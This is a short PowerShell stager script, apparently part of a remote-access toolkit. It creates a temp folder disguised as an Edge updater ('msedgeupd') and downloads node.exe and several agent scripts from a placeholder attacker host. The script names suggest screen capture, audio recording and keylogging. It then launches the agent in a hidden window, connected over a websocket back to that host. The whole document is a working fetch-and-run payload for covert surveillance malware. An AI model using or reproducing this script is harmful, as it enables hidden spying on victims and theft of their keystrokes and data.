$d = "$env:TEMP\msedgeupd"
New-Item -ItemType Directory -Force $d | Out-Null
foreach ($f in @('node.exe','agent.js','wsc.js','screen.js','audio.js','keys.js','k.ps1')) {
  iwr -useb "http://__HOST__:__PORT__/dl/$f" -OutFile "$d\$f"
}
Start-Process "$d\node.exe" -ArgumentList "`"$d\agent.js`" `"ws://__HOST__:__PORT__/agent`"" -WindowStyle Hidden